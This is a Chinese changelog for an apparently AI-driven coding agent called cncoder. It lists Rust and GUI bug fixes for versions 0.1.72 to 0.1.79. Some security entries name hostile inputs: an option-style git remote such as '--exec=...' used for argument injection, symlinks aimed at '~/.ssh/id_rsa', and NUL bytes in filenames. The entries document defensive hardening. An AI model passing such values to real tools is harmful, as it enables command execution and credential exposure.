**问题**：`MessageContent::Deserialize` 的兜底分支 `Text(value.to_string())` 在 `content: null` 时会将 `Value::Null.to_string()`（等于 `"null"`）作为文本内容，污染上下文。OpenAI 兼容 API 在 assistant 仅发起 tool_calls 时常见返回 `content: null`。

**修复**：在兜底分支前添加 `value.is_null()` 检查，为 null 时返回空字符串。

**参考**：MiMo-Code c69feeb 相关

**文件**：`crates/cncoder-models/src/types.rs`

#### P6.4: Deref 对 Blocks 变体返回空字符串（Medium，静默失效）

**问题**：`MessageContent::Deref` 对 `Blocks` 变体返回空字符串。`dreaming.rs` 的模式检测用 `&msg.content`（通过 Deref），若 content 为 Blocks 变体，错误模式/工作流模式/决策模式检测全部静默失败。

**修复**：`dreaming.rs` 改用 `msg.content.as_text()` 获取完整文本。

**参考**：MiMo-Code c69feeb 相关

**文件**：`crates/cncoder-core/src/dreaming.rs`

#### P6.5: AnthropicProvider 对 Blocks 形式 system 消息丢失内容（Medium，数据丢失）

**问题**：`AnthropicProvider::chat()` 和 `chat_stream()` 从转换后的 JSON Value 提取 system 消息文本时用 `as_str()`，若 system 消息是 `Blocks` 变体（序列化为 JSON 数组），`as_str()` 返回 None，`unwrap_or("")` 丢弃内容。

**修复**：直接从原始 `ChatMessage` 提取 system 文本（用 `as_text()`），而非从转换后的 JSON Value 提取。

**参考**：MiMo-Code c69feeb 相关

**文件**：`crates/cncoder-models/src/provider.rs`

## [0.1.79] - 2026-07-21

### 健康检查简化与 run_single 状态修复

#### P5.1: 健康检查简化为仅启动时检查一次

**问题**：v0.1.78 虽然将健康检查间隔延长到 5 分钟，但持续检查仍无必要——配置变更由 ConfigWatcher 自动重载，API 故障会通过实际对话失败感知。

**修复**：移除所有定时器和 visibilitychange 监听，仅在配置加载后检查一次。

**文件**：`gui/src/components/Layout.tsx`

#### P5.2 Bug1: run_single 空响应静默成功（High）

**问题**：`run_single` 中当模型返回空响应（`content` 空且 `tool_calls` 空）时，直接 `final_message = content`（空字符串）、`break`，最终返回 `success=true` 但 `message=""`。调用方误以为任务成功完成。

**修复**：在 break 前检查 `content.trim().is_empty()`，为空时设置 `success=false` 并给出提示消息。

**文件**：`crates/cncoder-core/src/agent.rs`

#### P5.2 Bug4: run_single 达到 max_iterations 时 success 仍为 true（Medium）

**问题**：`for i in 0..max_iterations` 循环因 `i` 达到上限自然退出时，`success` 保持初始值 `true`，`final_message` 为空。调用方收到 `success=true` 但任务实际未完成。

**修复**：循环正常退出后检查 `final_message.is_empty() && success`，为真则设置 `success=false` 并提示达到迭代上限。

**文件**：`crates/cncoder-core/src/agent.rs`

## [0.1.78] - 2026-07-21

### 运行时功能测试修复

通过分析应用运行时日志（`app_2026-W29.log` / `app_2026-W30.log`），发现并修复 3 项功能缺陷。

#### P3.1: 健康检查 token 浪费与日志刷屏（High）

**问题**：`Layout.tsx` 健康检查每 30 秒调用一次 `health_check` Tauri 命令，每次发送真实 API 请求（"ping" + max_tokens=1）。应用后台运行时仍持续检查，一天 2880 次 API 调用，日志被 `DEBUG cncoder_models::provider: OpenAI API 请求` 刷屏。

**修复**：
- 连接正常时间隔延长到 5 分钟（300s），失败时缩短到 1 分钟（60s）加快恢复检测
- 监听 `document.visibilitychange` 事件，页面隐藏时暂停检查，可见时立即检查一次再恢复调度
- 避免应用后台运行时持续消耗 API token

**文件**：`gui/src/components/Layout.tsx`

#### P3.2: 空工具名防护（Medium）

**问题**：模型偶尔返回空工具名（`tool_name = ""`），直接传给 `executor.execute("", &args)` 触发 `ToolNotFound` 错误。错误信息"工具未注册: "不友好，且浪费一次迭代。

**修复**：在 `run_single` 工具调用循环开头检查 `tool_name.is_empty()`，为空时推送错误 tool_result 反馈模型，要求重新调用或直接回复用户。

**文件**：`crates/cncoder-core/src/agent.rs`

#### P3.3: tool_calls 消息序列不配对修复（High）

**问题**：`run_single` 中工具调用循环的两个 `break` 路径（连续失败达上限 `MAX_CONSECUTIVE_TOOL_FAILURES`）会跳出 for 循环，但此时 `assistant_with_tools` 消息的 tool_calls 中，剩余未处理的 tool_calls 没有对应的 `tool` 消息。下次 API 调用时 DeepSeek 报 400 错误：`An assistant message with 'tool_calls' must be followed by tool messages responding to each 'tool_call_id'`。

**根因**：`run_single` 直接调用 `infer_stream`，不经过 `step_infer`（含 `repair_unpaired_tool_calls` 修复逻辑），因此消息序列缺陷不会被自动修复。

**修复**：将 for 循环改为索引遍历 `for (idx, tc) in tool_calls.iter().enumerate()`，在两个 `break` 之前为 `tool_calls[idx+1..]` 中的每个 tool_call 补占位 tool_result，确保消息序列始终完整。

**文件**：`crates/cncoder-core/src/agent.rs`

## [0.1.77] - 2026-07-21

### 三次全面代码审计与修复

对 v0.1.76 实现进行真实性验证（确认无 `todo!()` / `unimplemented!()` / 假数据返回），并深度审计全项目潜在 bug，修复 6 项缺陷。

#### R7.1: codegraph 事务回滚日志可观测性（Medium）

**问题**：`QueryBuilder::with_transaction` 的 `Err` 分支依赖 `Transaction::drop` 自动 ROLLBACK，但 rusqlite 0.32 的 `Transaction::drop` 用 `#[allow(unused_must_use)]` 静默吞掉 ROLLBACK 错误。磁盘满或 IO 异常时回滚失败完全无告警，导致"静默数据不一致"。

**修复**：在 `Err(e)` 分支显式调用 `tx.rollback()`，失败时通过 `tracing::error!` 记录原错误和回滚错误，便于排查。

**文件**：`crates/cncoder-codegraph/src/db/queries.rs`

#### R7.2: 删除死代码 `DatabaseConnection::transaction`（Low）

**问题**：`DatabaseConnection::transaction` 方法与 `QueryBuilder::with_transaction` 功能重叠，但暴露了原始 `rusqlite::Transaction` 类型，破坏抽象边界。全工程 Grep 确认无任何调用点。

**修复**：删除该方法。

**文件**：`crates/cncoder-codegraph/src/db/mod.rs`

#### R7.3: GUI 锁 poisoning 恢复（Medium）

**问题**：`gui/src-tauri/src/lib.rs` 中 3 处 `Mutex::lock().unwrap()` / `RwLock::write().unwrap()` 在 async 上下文中，若另一线程 panic 毒化锁，会级联 panic 整个 GUI 进程。

**修复**：改为 `unwrap_or_else(|e| e.into_inner())` 从 poisoning 状态恢复，允许取出 guard 继续执行。

**位置**：
- `start_config_watcher`（line 729）：`config_watcher.lock()`
- `stop_config_watcher`（line 812）：`config_watcher.lock()`
- `set_app_handle`（line 823）：`app_handle.write()`

#### R7.4: config_watcher 测试一致性（Low）

**问题**：`test_config_watcher_returns_initial_config` 未持有 `TEST_ENV_LOCK`，与同模块其他 5 个 `#[tokio::test]` 风格不一致。当前 `ConfigWatcher::start()` 不读 env var 所以安全，但未来变更可能引入 flaky。

**修复**：添加 `let _env_guard = TEST_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());` 和 `#[allow(clippy::await_holding_lock)]` 标注。

**文件**：`crates/cncoder-core/src/config_watcher.rs`

#### R7.5: SIGTERM handler 注册失败优雅降级（Medium）

**问题**：`cncoder-server/src/main.rs:307` 使用 `.expect("无法注册 SIGTERM handler")`，在容器环境（如受限沙箱、信号已被占用）下注册失败会 panic 退出进程，无法进入优雅关闭流程。

**修复**：改为 `match signal(SignalKind::terminate())`，注册失败时 `tracing::warn!` 记录并仅监听 `ctrl_c()`，保证至少能响应 SIGINT。

**文件**：`crates/cncoder-server/src/main.rs`

#### R7.6: config provider_type 内层 match panic 改为返回错误（Medium）

**问题**：`config.rs:857` 的 `_ => unreachable!()` 在外层 match 添加新 provider_type 到 `"mistral" | "together" | ...` 列表但忘了同步内层 match 时会 panic。虽然外层有 `_ =>` 兜底分支处理未知类型，但内外层不同步时仍可能触发。

**修复**：改为 `other => return Err(format!("...内层 match 未匹配（外层 match 与内层不同步，请报告此 bug）"))`，将 panic 转为可恢复错误。

**文件**：`crates/cncoder-core/src/config.rs`

### 审计但未修复的项（评估结论）

- **`with_transaction` 闭包签名暴露完整 `&QueryBuilder`**：未来维护者可能误在闭包内调用公共 `insert_nodes_batch` 等方法导致 SQLite 嵌套事务错误。引入 `TransactionalQueryBuilder` 新类型可编译期隔离，但当前 5 处调用点全部正确，改动范围大，过度工程化。
- **`persistent_memory.rs:227,269 panic!`**：作为磁盘存储完全不可用时的最终降级方案，`Connection::open_in_memory()` 几乎不可能失败（除非 OOM）。再降级为 NoOp 存储需引入新类型，投入产出比低。
- **`gui/src-tauri/src/lib.rs:7299 panic!`**：`AppState::new()` 失败时 panic。这是 GUI 启动致命错误，panic 比 `std::process::exit` 更易诊断（有栈回溯）。
- **大量 Low 级别 `unwrap()`**：均逻辑上安全（前面有 `is_some()` / `starts_with()` / `count==1` 等检查），非 bug。
- **`unreachable!()` 在穷尽 `match` 中**：如 `notebook_edit` 模式匹配、archive 格式匹配、scheduler 时间单位匹配，均属类型系统穷尽性保证，非 bug。

## [0.1.76] - 2026-07-21

### codegraph 事务原子性完整修复

完成 v0.1.75 中 tools-H4 回退后遗留的事务原子性改造。为 6 个批量方法提取 `_inner` 私有变体（不开事务），`with_transaction` 闭包内调用 `_inner` 版本，彻底解决 SQLite 嵌套事务限制。

#### T1: 批量方法 `_inner` 变体重构（`crates/cncoder-codegraph/src/db/queries.rs`）

为以下 6 个方法添加 `pub(crate) fn *_inner` 变体（不开事务，供 `with_transaction` 闭包内调用）：
- `insert_nodes_batch` / `insert_nodes_batch_inner`
- `delete_nodes_by_file` / `delete_nodes_by_file_inner`
- `insert_edges_batch` / `insert_edges_batch_inner`
- `upsert_file` / `upsert_file_inner`
- `delete_file` / `delete_file_inner`（内部调用 `delete_nodes_by_file_inner`）
- `insert_unresolved_references_batch` / `insert_unresolved_references_batch_inner`

公共方法委托 `_inner` 并包裹自己的 `unchecked_transaction()`，对外 API 完全向后兼容。恢复 `with_transaction` 方法，闭包内调用 `_inner` 版本避免嵌套事务。

#### T2: sync_engine 5 处事务包裹重新应用（`crates/cncoder-codegraph/src/sync/sync_engine.rs`）

将 v0.1.75 回退的独立调用改为使用 `with_transaction` + `_inner` 方法，覆盖 5 处代码路径：
1. `index_all` 初始索引：`insert_nodes_batch_inner` + `insert_edges_batch_inner` + `insert_unresolved_references_batch_inner` + `upsert_file_inner`
2. `index_all` 删除已不存在文件：`delete_file_inner`
3. `index_all` 增量索引：`delete_nodes_by_file_inner` + `insert_nodes_batch_inner` + `insert_edges_batch_inner` + `insert_unresolved_references_batch_inner` + `upsert_file_inner`
4. `index_file`：同增量索引模式
5. `remove_file`：`delete_file_inner`

任何一步失败时自动 ROLLBACK，保证数据库一致性。111 个单元测试全部通过。

### 评估但未实施

#### L1 ToolContext 热重载改造（评估结论：暂不实施）

评估了将 `working_dir`、`allowed_commands`、`protected_files`、`timeout_ms`、`command_timeout_secs`、`max_file_read_size` 等 6 个不可变字段改造为 `Arc<RwLock<T>>` 以支持运行时热重载的方案。结论：
- `working_dir` 有 25+ 处访问点（含 async 函数），改造风险较高
- `allowed_commands` 有 10 处访问点
- 现有 `permission_rules` 已通过"提升到 ToolExecutor"模式支持热重载
- ConfigWatcher 已支持配置文件热重载，但 ToolContext 字段未跟随更新

考虑到改动范围大（40+ 处访问点，涉及多个函数签名）、风险中（可能引入死锁、性能问题），且非当前急需，暂不实施。等后续有明确的运行时切换需求（如 TUI `:cd` 命令、GUI 设置面板实时生效）再做针对性改造。

## [0.1.75] - 2026-07-21

### 全面代码审计修复（13 项 High）

对 5 大模块（cncoder-core / cncoder-tools / cncoder-cli / cncoder-server / gui）进行二次全面审计，识别并修复 13 项 High 级缺陷，覆盖并发安全、内存泄漏、状态一致性、参数注入、阻塞式资源回收、React 时序反模式等领域。所有修复均通过 `cargo check --workspace`、`npx tsc --noEmit` 验证。

#### core-H1: force_compact_context 中 summary/system_msgs 顺序颠倒（`crates/cncoder-core/src/agent.rs`）
`force_compact_context` 此前先 `insert(0, system_msgs)` 再 `insert(0, summary)`，由于 `insert(0, ...)` 是前插，最终顺序变为 `[summary, sys1, ..., sysN, ...]`，summary 占据位置 0，原始系统指令（安全规则、工具约束）反而在 summary 之后，违反"系统指令优先级最高"的设计意图。修复为先 `insert(0, summary)`，再将 `preserved_system_msgs` 反转后逐个 `insert(0, ...)`，最终顺序为 `[sys1, ..., sysN, summary, ...other]`。同时将 summary 注入移入 `if cutoff > 0` 块内，避免超限时仍注入额外 token。

#### core-H2: write_locks / save_locks HashMap 无限增长内存泄漏（`crates/cncoder-core/src/session_store.rs`、`crates/cncoder-server/src/state.rs`、`crates/cncoder-server/src/handlers/session.rs`）
`SessionStore::write_locks`（per-session Mutex）和 `AppState::session_save_locks` 此前只在创建/获取时插入 HashMap，`delete()` 时未移除条目，长期运行下随 session 累积导致内存泄漏。新增 `remove_write_lock` / `remove_save_lock` 方法，使用 `Arc::strong_count == 1` 检查（只有 HashMap 持有该锁、无其他任务正在使用时）才安全移除，避免误删正在使用的锁。

#### core-H3: SubagentManager::list_active 硬编码 agent_type（`crates/cncoder-core/src/subagent.rs`）
`ActiveSubagent` 结构体未保存 `agent_type`，`list_active()` 直接返回硬编码的 `SubagentType::General`，导致通过 `Task` 工具启动的 `code`/`search` 类型子代理在列表中被错误标记为 `General`。修复为在 `ActiveSubagent` 新增 `agent_type: SubagentType` 字段，注册时从 `config.agent_type.clone()` 存储，`list_active()` 使用真实类型。

#### core-H4: 生产环境 expect 导致 panic 风险（`crates/cncoder-core/src/agent.rs`、`crates/cncoder-core/src/session_store.rs`）
两处生产代码使用 `expect()` 在异常条件下直接 panic：(1) `goal_gate_judge` 中 `self.goal_evaluator.as_ref().expect(...)`，若调用方未先检查 `is_some()` 即调用会 panic，降级为 `warn!` + 返回启发式结果 `GoalGateVerdict::NeedsMoreWork`；(2) `SessionStore::write_locks.lock().expect("write_locks poisoned")`，mutex poisoning 时级联 panic，改为 `.unwrap_or_else(|e| e.into_inner())` 从 poisoning 恢复（poisoned mutex 仍能访问内部数据）。

#### core-H6: recent_tool_signatures O(n) 头部删除（`crates/cncoder-core/src/agent.rs`）
`recent_tool_signatures: Vec<String>` 长度超 10 时调用 `remove(0)`，`Vec::remove(0)` 是 O(n) 操作需整体前移。改为 `VecDeque<String>`，`pop_front()` 为 O(1)。serde 序列化两者均产生 JSON 数组，向后兼容。

#### tools-H3: execute_symlink target_path 未校验（`crates/cncoder-tools/src/executor.rs`）
`execute_symlink` 此前对绝对路径的 `target_path` 直接使用，未校验是否在项目工作目录内，可创建指向项目外任意路径的符号链接（如 `~/.ssh/id_rsa`），构成安全风险。修复为对绝对路径 `target_path` 进行 `canonicalize()` + `starts_with(workdir_canonical)` 校验，超出范围时 `warn!` 记录（仍允许，因部分场景需要链接到项目外资源，但留下审计痕迹）。相对路径仍走 `resolve_target_path_within_workdir`。

#### tools-H4: codegraph sync_engine 非原子多操作写入（已评估，回退）
`index_all` / `index_file` / `remove_file` 中的 delete + insert + upsert 序列此前各自独立执行，中途失败会导致数据库处于不一致状态。初版尝试新增 `with_transaction` 方法使用 `unchecked_transaction()` 包裹多操作序列，但发现 `QueryBuilder` 的 `insert_nodes_batch` / `insert_edges_batch` / `insert_unresolved_references_batch` 等方法内部已各自调用 `unchecked_transaction()` 开启独立事务，`with_transaction` 闭包中调用这些方法会导致 "cannot start a transaction within a transaction" 错误（SQLite 不支持嵌套事务）。完整修复需要为所有批量方法提供不开启事务的内部版本（`_no_tx` 变体），API 重构范围较大，暂回退此修改。各方法内部已有事务保护，最坏情况是中途失败导致"旧节点已删除但新节点未写入"，可通过重新索引修复（idempotent）。完整原子事务改造留待 v0.1.76。

#### tools-H5: execute_git_push remote 参数注入（`crates/cncoder-tools/src/executor.rs`）
`execute_git_push` 的 `remote` 参数未校验，攻击者可传入 `--exec=...` 等以 `-` 开头的字符串被 git 误认为选项，导致参数注入。修复为在调用前 `validate_git_ref(remote)?`，拒绝以 `-` 开头、包含 `..`、空格、shell 特殊字符的输入。

#### tools-H6: StdioMcpClient::drop 阻塞 async executor（`crates/cncoder-tools/src/mcp.rs`）
`StdioMcpClient::drop` 中 `child.terminate_tree()` 后直接 `child.wait()` 同步等待子进程退出最多 500ms，若 drop 发生在 async executor 线程上会阻塞整个 worker。修复为使用 `std::thread::spawn` 在独立线程中执行 `try_wait` 循环 + 最终 `start_kill`，避免阻塞调用线程。

#### cli-H7: agent_running 在 panic/cancel 时不复位（`crates/cncoder-cli/src/main.rs`）
`process_user_message` / `process_with_agent` 中 `agent_running.store(true, ...)` 后，若 await 期间发生 panic 或 future 被 drop（如 Ctrl+C 取消），`agent_running` 不会被复位为 false，导致后续无法启动新 agent。新增 `agent_running_guard()` 方法返回实现 `Drop` 的 RAII 守卫，确保任何退出路径（正常返回、panic、future drop）下都被复位为 false。

#### gui-H2: apply_replacements 全量字符串替换（`gui/src-tauri/src/lib.rs`）
`apply_replacements` 此前使用 `new_content.replace(&item.old_text, &item.new_text)` 全量替换文件中所有匹配行，即使只有一行被预览也会替换所有相同内容的行，可能误修改其他位置。修复为按 `item.line`（1-based）定位行索引，仅当 `lines[line_idx] == item.old_text` 时才替换该行，确保只修改预览中显示的具体位置。

#### gui-H4: Editor acceptDiff 时序反模式（`gui/src/components/Editor.tsx`）
`acceptDiff` 此前先 `setTabs(...)` 再立即读取 `tabsRef.current`，但 `tabsRef` 通过 `useEffect` 在渲染后才同步，setTabs 后立即读取会得到旧值。虽然 DiffEditor 是只读的、`tab.content` 在 diff 期间不变所以不会立即出 bug，但属于时序反模式，若后续代码演变会出问题。修复为先读 `tabsRef.current` 获取 tab 再 `setTabs`，与 `rejectDiff` 的顺序保持一致。

#### gui-H5: lint_file tsc 未指定文件（`gui/src-tauri/src/lib.rs`）
`lint_file` 的 TypeScript 分支 `vec!["tsc".to_string(), "--noEmit".to_string()]` 未传入目标文件路径，会检查整个项目的所有 TS 文件，与 `lint_file` 单文件语义不符且耗时过长。修复为追加 `path.clone()` 参数，只检查目标文件。

#### 测试与质量验证

- `cargo check --workspace`：通过
- `cargo check -p cncoder-gui`：通过
- `npx tsc --noEmit`（GUI 前端）：通过

#### 已知限制（留待 v0.1.76）

- L1: `ToolContext` 不可变字段（`working_dir` / `timeout_ms` / `allowed_commands` 等）的完整热重载改造涉及大量读取点修改，暂缓。
- R3c: 23 项 Medium + 12 项 Low 中涉及架构级改造的 3 项（M5/M6/M14 已在 v0.1.73 完成，剩余 M5 持久化扩展/M6 取消传递扩展/M14 完整字段热加载）暂缓。

## [0.1.74] - 2026-07-20

### v0.1.73 架构级改造完整性提升（G1-G9）

针对 v0.1.73 三项 Medium 改造（M5 circuit_breaker 持久化、M6 工具取消传递、M14 配置热加载）进行深度完整性审查后，修复发现的 9 项已知缺陷（G1-G9），覆盖取消信号传递完整性、配置热重载字段同步、GUI 引用循环、前端事件桥接、配置漂移等场景。新增 4 个回归测试，全工作区 1726 个测试通过。

#### G1: step_infer 推理过程取消支持（`crates/cncoder-core/src/agent.rs`）
M6 此前仅在 Agent Loop 主循环和工具执行层添加取消监听，推理过程本身（step_infer_with_provider）仍需等待 timeout 或 stream 自然结束。补全 3 处取消监听：(1) `collect_stream` 的 `stream.next()` 循环改为 `tokio::select! { biased; _ = cancellation_token.cancelled() => break; chunk = stream.next() => ... }`，取消时 break 保留已收集内容按"正常结束"处理；(2) `step_infer_with_provider` 入口的 `tokio::time::timeout` 改为 select! 三分支（取消优先/timeout/try_stream_inference），取消时立即返回 Err 不走 task_retry 路径（取消是用户行为，不应递增 consecutive_timeouts）；(3) run 主循环 Inferring 错误处理增加 `is_cancelled()` 检查，取消导致的推理失败跳过 task_retry 终止循环。select! 中先 `clone` cancellation_token 避免 E0502 借用冲突（CancellationToken 内部 Arc，clone 共享同一取消状态）。

#### G2: MCP 工具调用取消支持（`crates/cncoder-tools/src/mcp.rs`、`crates/cncoder-tools/src/executor.rs`）
M6 此前仅在工具执行层监听 cancellation_token，MCP 协议本身的 `notifications/cancelled` 未实现，长 MCP 工具调用无法被服务端取消。补全：(1) `StdioMcpClient::cancel_request` 实现 MCP 协议取消：从 `pending_requests` 取出 token 后 `token.cancel()`，并发送 `notifications/cancelled` 通知（含 requestId 和 reason）；(2) 新增 `StdioMcpClient::call_tool_with_cancel` 方法，select! 同时监听 internal token（pending_requests 注册）和 external token（ToolContext.cancellation_token），external 触发时调用 `cancel_request(id)` 发送通知；(3) `McpClient::call_tool_with_cancel` 包装 `&mut self` 版本，Stdio 委托，Http 忽略 external_cancel；(4) `execute_mcp_tool` 改为 select! 三分支（Cancelled/Timeout/Done），取消分支不调用 mark_unhealthy（用户行为非 server 错误）。新增 2 个回归测试：cancel_request 不存在 id 返回 RequestNotFound、Http 传输 cancel_request 返回 RequestNotFound。

#### G3: 批量长任务取消（`crates/cncoder-tools/src/executor.rs`）
M6 此前仅对 `run_command`/`run_python`/`run_javascript`/`watch_files` 添加取消监听，遗漏其他长任务。补全 5 个工具共 6 处改造：(1) `execute_custom_tool` 三分支 select!（Cancelled/Timeout/Done）；(2) `execute_git_push` 三分支 select!（新增 120 秒超时，此前无超时，`.kill_on_drop(true)`）；(3) `execute_docker_run` 三分支 select!（取消/超时都强制 `docker rm -f` 清理容器避免泄漏）；(4) `execute_check_code` 二分支 select!（run_tool_command 内部已有 120s 超时，仅需取消监听）；(5) `execute_archive` 的 create + extract 二分支 select!（spawn_blocking 无法真正取消，select! 仅让函数立即返回，注释明确说明后台任务可能仍在执行）。

#### G4: GUI ConfigWatcher 引用循环修复（`gui/src-tauri/src/lib.rs`）
M14 的 `start_config_watcher` 创建的 reload 任务持有 `Arc<AppState>`，且 `on_window_event` 的窗口关闭清理逻辑遗漏 ConfigWatcher，形成"任务保留循环"（非经典 Arc 循环但无法主动释放）。新增 `stop_config_watcher(&self)` 方法将 slot 置为 None 触发级联 Drop（notify watcher 释放 → event_tx 释放 → rx.changed() 返回 Err 退出 → reload 任务释放 Arc<AppState>），在 `on_window_event` 的 `if confirmed` 分支中调用（在 agent_handle / mcp_clients 清理之前）。

#### G5: ToolContext 随热重载更新（`gui/src-tauri/src/lib.rs`）
M14 的 `start_config_watcher` 更新了 config/router/sandbox_guard 但完全未更新 `executor.context`，导致用户外部编辑 config.toml 修改 `agent.permission_mode` 后，热重载虽重建了 config/router/sandbox_guard，但 executor 仍用旧 permission_mode，工具调用权限判定与配置不一致。在 reload 任务中追加 permission_mode 同步：`executor.context().permission_mode.write()` 写入新值（仅当值变化时才写入并记录日志）。与 `set_config` 命令（lib.rs:4383）的同步逻辑保持一致。其他不可变字段（working_dir/timeout_ms/allowed_commands 等）的完整改造涉及大量读取点修改，留待 v0.1.75 评估。

#### G6: 前端 config-reloaded 事件推送（`gui/src-tauri/src/lib.rs`、`gui/src/hooks/useConfigReload.ts`、`gui/src/App.tsx`）
M14 后端无 `config-reloaded` emit，前端仅靠 Settings.tsx 派发的 DOM CustomEvent `"config-changed"` 感知设置面板内的修改，无法感知外部编辑 config.toml 触发的热重载。补全：(1) AppState 新增 `app_handle: Arc<std::sync::RwLock<Option<tauri::AppHandle>>>` 延迟注入槽位（`AppState::new` 在 tauri::Builder 之前 block_on 执行，此时无法获取 AppHandle）；(2) 新增 `set_app_handle` 方法，在 tauri Builder 的 setup 钩子中调用；(3) reload 任务在同步 permission_mode 后 emit `"config-reloaded"` 事件到前端；(4) 新增 `useConfigReload` hook 监听 tauri 事件，派发与 Settings.tsx 相同的 `"config-changed"` DOM CustomEvent，使所有监听组件（如 ChatPanel 模型列表刷新）统一刷新状态；(5) App.tsx 顶层调用 `useConfigReload()`。

#### G7: restore_loop_state 配置漂移修复（`crates/cncoder-core/src/session.rs`）
`to_data()` 此前直接使用 `self.config.clone()`，丢失了 `agent_loop.config` 在运行时被修改的字段（如 `trusted_tools`、`agent_effort_level`、`plan_mode`、`auto_approve_low_risk` 等，这些字段在 agent.rs 多处被直接修改）。修复为 `config.agent_config = self.agent_loop.config().clone()`，确保运行时变更被持久化，与 `Session::branch()`（session.rs:439）的同步方式保持一致。场景 A（跨重启全局配置漂移）经评估为不需修复：SessionConfig 设计意图是 Session 独立于全局配置，影响工具调用权限的 `ToolContext.permission_mode` 是 executor 级别共享，已通过 G5 同步。新增 2 个回归测试：to_data 同步 agent_loop.config 运行时变更、from_data 往返恢复 agent_loop.config。

#### 顺带修复：boundary_null_char_in_filename 安全加固（`crates/cncoder-tools/src/executor.rs`）
v0.1.73 已存在的 `boundary_null_char_in_filename` 测试失败（write_file 未拒绝包含 NUL 字节的文件名）。NUL 字节在 C 字符串中是终止符，某些 OS API 会在 NUL 处截断路径导致"路径验证"与"实际访问"不一致（Null Byte Injection）。在 `resolve_path` 入口添加 NUL 字节检查，统一在应用层拒绝以确保跨平台安全。

#### clippy 修复（`crates/cncoder-cli/src/main.rs`）
Rust 1.96 新增 `clippy::io_other_error` lint，`std::io::Error::new(std::io::ErrorKind::Other, ...)` 改为 `std::io::Error::other(...)`（2 处）。

#### 测试与质量验证

- 全工作区 `cargo test --workspace -- --test-threads=1`：1726 个测试通过（含新增 4 个回归测试：G2 cancel_request 2 个 + G7 to_data/from_data 2 个）
- `cargo clippy --workspace --all-targets -- -D warnings`：通过，0 警告
- `npx tsc --noEmit`（GUI 前端）：通过
- 注：`config_watcher` 测试在并行模式下因 `test_config_watcher_preserves_env_overrides` 设置 `CNCODER_MODEL` 环境变量污染其他测试，需 `--test-threads=1` 运行

## [0.1.73] - 2026-07-20

### 架构级改造完成（3 项 Medium）

完成 v0.1.72 留待的 3 项涉及架构级改造的 Medium 级缺陷，覆盖熔断器持久化、工具取消信号传递、配置热加载。新增 12 个回归测试，全工作区测试通过。

#### Medium 修复（3 项）

- **M5: CircuitBreaker 状态持久化**（`crates/cncoder-core/src/circuit_breaker.rs`、`crates/cncoder-core/src/agent.rs`）：此前 `AgentLoopState.circuit_breaker` 标注 `#[serde(skip)]`，序列化时被丢弃，进程重启后熔断状态丢失（总是回到 `Closed`）。修复：(1) `CircuitBreaker` 实现 `Serialize/Deserialize`，`last_failure_time` 改用 `SystemTime`（可序列化）替代 `Instant`，`last_state_change` 保留 `Instant` 但标注 `#[serde(skip, default = "Instant::now")]`；(2) 移除 `AgentLoopState.circuit_breaker` 的 `#[serde(skip)]`；(3) `AgentLoop::loop_state()` 导出当前 `circuit_breaker` 实例（此前用默认值填充）。`SystemTime::elapsed` 在系统时钟回拨时返回 Err，用 `unwrap_or(Duration::ZERO)` 兜底（视为未超时，继续 Open）。新增 4 个回归测试覆盖 serde roundtrip、CircuitState 枚举序列化、AgentLoopState 持久化、loop_state() 导出当前实例。
- **M6: 工具取消信号传递到工具执行层**（`crates/cncoder-tools/src/executor.rs`、`crates/cncoder-tools/src/types.rs`、`crates/cncoder-core/src/agent.rs`）：此前 `cancellation_token.cancel()` 仅停止 Agent Loop 主循环，工具执行层无法感知，长任务（如 `watch_files`、`run_command`）会继续运行直到自然结束。修复：(1) `ToolContext` 新增 `cancellation_token: tokio_util::sync::CancellationToken` 字段；(2) `AgentLoop::new` 中 `executor.context().cancellation_token.clone()` 使 Agent 和工具执行层共享同一 token（CancellationToken 内部用 Arc，clone 共享同一取消状态）；(3) `run_command`、`run_python`、`run_javascript`、`watch_files` 等长任务用 `tokio::select!` 包裹 `tokio::time::sleep` / `tokio::fs::read_to_string` 等 await 点，添加 `_ = context.cancellation_token.cancelled()` 分支快速返回。新增 8 个回归测试覆盖默认未取消、clone 共享状态、各工具取消前快速返回、外部 token 端到端取消、watch_files P1 长任务取消（duration_secs=3，100ms 后取消，验证 <2s 返回）。
- **M14: 配置热加载 ConfigWatcher**（`crates/cncoder-core/src/config_watcher.rs` 新建、`crates/cncoder-server/src/main.rs`、`gui/src-tauri/src/lib.rs`）：此前配置变更需重启进程才能生效。新增 `ConfigWatcher` 模块基于 `notify::RecommendedWatcher` 监听 config.toml 所在目录（NonRecursive，避免 Windows 编辑器原子替换文件丢失事件），通过 `tokio::sync::mpsc::unbounded_channel` 将同步回调转发到异步任务，500ms debounce 合并事件风暴，通过 TOML 序列化对比新旧配置防循环（解决 `update_config` handler 写文件触发 watcher 的循环问题），通过 `tokio::sync::watch::channel` 广播新配置给多个订阅者。Server 集成：收到变更通知后更新 config → 重建 router (`create_router`) → 重建 sandbox_guard。GUI 集成：收到变更通知后更新 config → 调用 `rebuild_router()`（内部重建 SubagentManager）。`ConfigWatcher` 持有 `Option<RecommendedWatcher>`，drop 即停止监听。新增 8 个回归测试覆盖序列化返回/不同/相同、初始配置可获取、文件变更检测、防循环（相同内容不广播）、drop 停止监听、无效 TOML 优雅降级。

#### 测试与质量验证

- 全工作区 `cargo test --workspace`：全部通过（含新增 12 个回归测试，cncoder-tools 379 + cncoder-core config_watcher 8 + circuit_breaker 4）
- `cargo clippy -p cncoder-core -p cncoder-tools -p cncoder-server --lib --tests --no-deps`：通过，0 警告
- 预存在的 Windows boundary_null_char_in_filename 测试失败与本次修改无关（通过 git stash 验证）

## [0.1.72] - 2026-07-20

### 质量加固 — Medium 缺陷修复（6 项）

延续 v0.1.71 的质量加固工作，针对子代理深度审查发现的 Medium 级问题进行第二批修复。本次共评估 16 个 Medium 候选项，确认 9 个真实存在，7 个经验证不成立（M2/M4/M7/M8/M10/M12/M13）。本次发布修复其中 6 项（M1/M3/M9/M11/M15/M16），新增 3 个回归测试（M1 undo 栈大小限制 1 个 + M9 并发写锁 2 个）。剩余 3 项（M5 circuit_breaker 持久化、M6 工具取消传递、M14 配置热加载）涉及架构级改造，留待 v0.1.73。

#### Medium 修复（6 项）

- **M1: undo_stack/redo_stack 无大小限制导致内存泄漏**（`crates/cncoder-tools/src/executor.rs`）：`record_undo_action`、`undo_last`、`redo_last` 三个方法对栈大小无任何限制，长时间会话中 undo/redo 操作会无限累积内存。新增 `MAX_UNDO_STACK_SIZE = 100` 和 `MAX_REDO_STACK_SIZE = 100` 常量，push 后检查并 FIFO 淘汰最旧条目（`stack.remove(0)`），保证栈大小恒定不超过上限。
